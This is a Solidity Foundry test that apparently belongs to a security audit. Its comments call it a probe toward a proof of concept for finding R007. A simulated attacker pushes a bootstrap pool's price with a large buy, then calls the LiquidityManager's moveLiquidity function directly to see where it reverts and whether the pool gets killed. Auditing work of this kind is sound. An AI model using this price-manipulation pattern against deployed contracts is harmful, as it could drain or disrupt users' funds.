// SPDX-License-Identifier: MIT
pragma solidity ^0.8.25;

import {Test} from "forge-std/src/Test.sol";
import {ERC20} from "@openzeppelin/contracts/token/ERC20/ERC20.sol";
import {Ownable} from "@openzeppelin/contracts/access/Ownable.sol";
import {LiquidityManager} from "src/LiquidityManager.sol";
import {BootstrapPool} from "src/BootstrapPool.sol";
import {AgentFactory} from "src/AgentFactory.sol";
import {Agent} from "src/Agent.sol";

contract MockERC20 is ERC20 {
    constructor() ERC20("M", "M") {}
    function mint(address to, uint256 a) external { _mint(to, a); }
}

// Diagnostic probe: drive moveLiquidity as far as it goes and report WHERE it reverts.
// Not the final PoC. Purpose: determine whether the finding's harm is reachable pre-Fraxswap.
contract R007_PoC_Test is Test {
    MockERC20 ccy;
    MockERC20 agentToken;
    AgentFactory factory;
    LiquidityManager mgr;
    BootstrapPool pool;
    address attacker = makeAddr("attacker");

    function setUp() public {
        ccy = new MockERC20();
        agentToken = new MockERC20();
        factory = new AgentFactory(ccy, 0);
        // minimal Agent stub is hard; we only need owner()==factory and targetCCYLiquidity()
        // Construct LiquidityManager directly with owner = address(factory)
        mgr = new LiquidityManager(
            ccy,
            agentToken,
            address(factory), // owner -> AgentFactory
            address(this),     // agent (anything)
            1e18,              // initialPrice
            100e18,            // targetCCYLiquidity
            1_000_000e18,      // initialLiquidity
            100                // fee
        );
        // fund manager with agent tokens for bootstrap pool seeding
        agentToken.mint(address(mgr), 1_000_000e18);
        mgr.initializeBootstrapPool();
        pool = mgr.bootstrapPool();
    }

    // Just see how far the constant-factory call gets.
    function test_probe_where_it_reverts() public {
        // fund manager with some currency so balanceOf > 0
        ccy.mint(address(mgr), 500e18);

        // Attacker pushes spot price: buy agent tokens with ccy
        ccy.mint(attacker, 10_000e18);
        vm.startPrank(attacker);
        ccy.approve(address(pool), type(uint256).max);
        // push price up: buy a big chunk
        pool.buy(9_000e18, attacker);
        (uint256 rc, uint256 ra) = pool.getReserves();
        emit log_named_uint("reserveCCY", rc);
        emit log_named_uint("reserveAgent", ra);
        emit log_named_uint("price", pool.getPrice());
        // Now call moveLiquidity directly; expect revert at getPair (no code at constant)
        (bool ok, bytes memory data) = address(mgr).call(abi.encodeWithSignature("moveLiquidity()"));
        emit log_named_string("moveLiquidity ok", ok ? "TRUE" : "FALSE");
        if (!ok) {
            emit log_named_bytes("revert data", data);
        }
        vm.stopPrank();

        // report whether pool got killed (state change pre-Fraxswap)
        emit log_named_string("pool.killed", pool.killed() ? "TRUE" : "FALSE");
    }
}
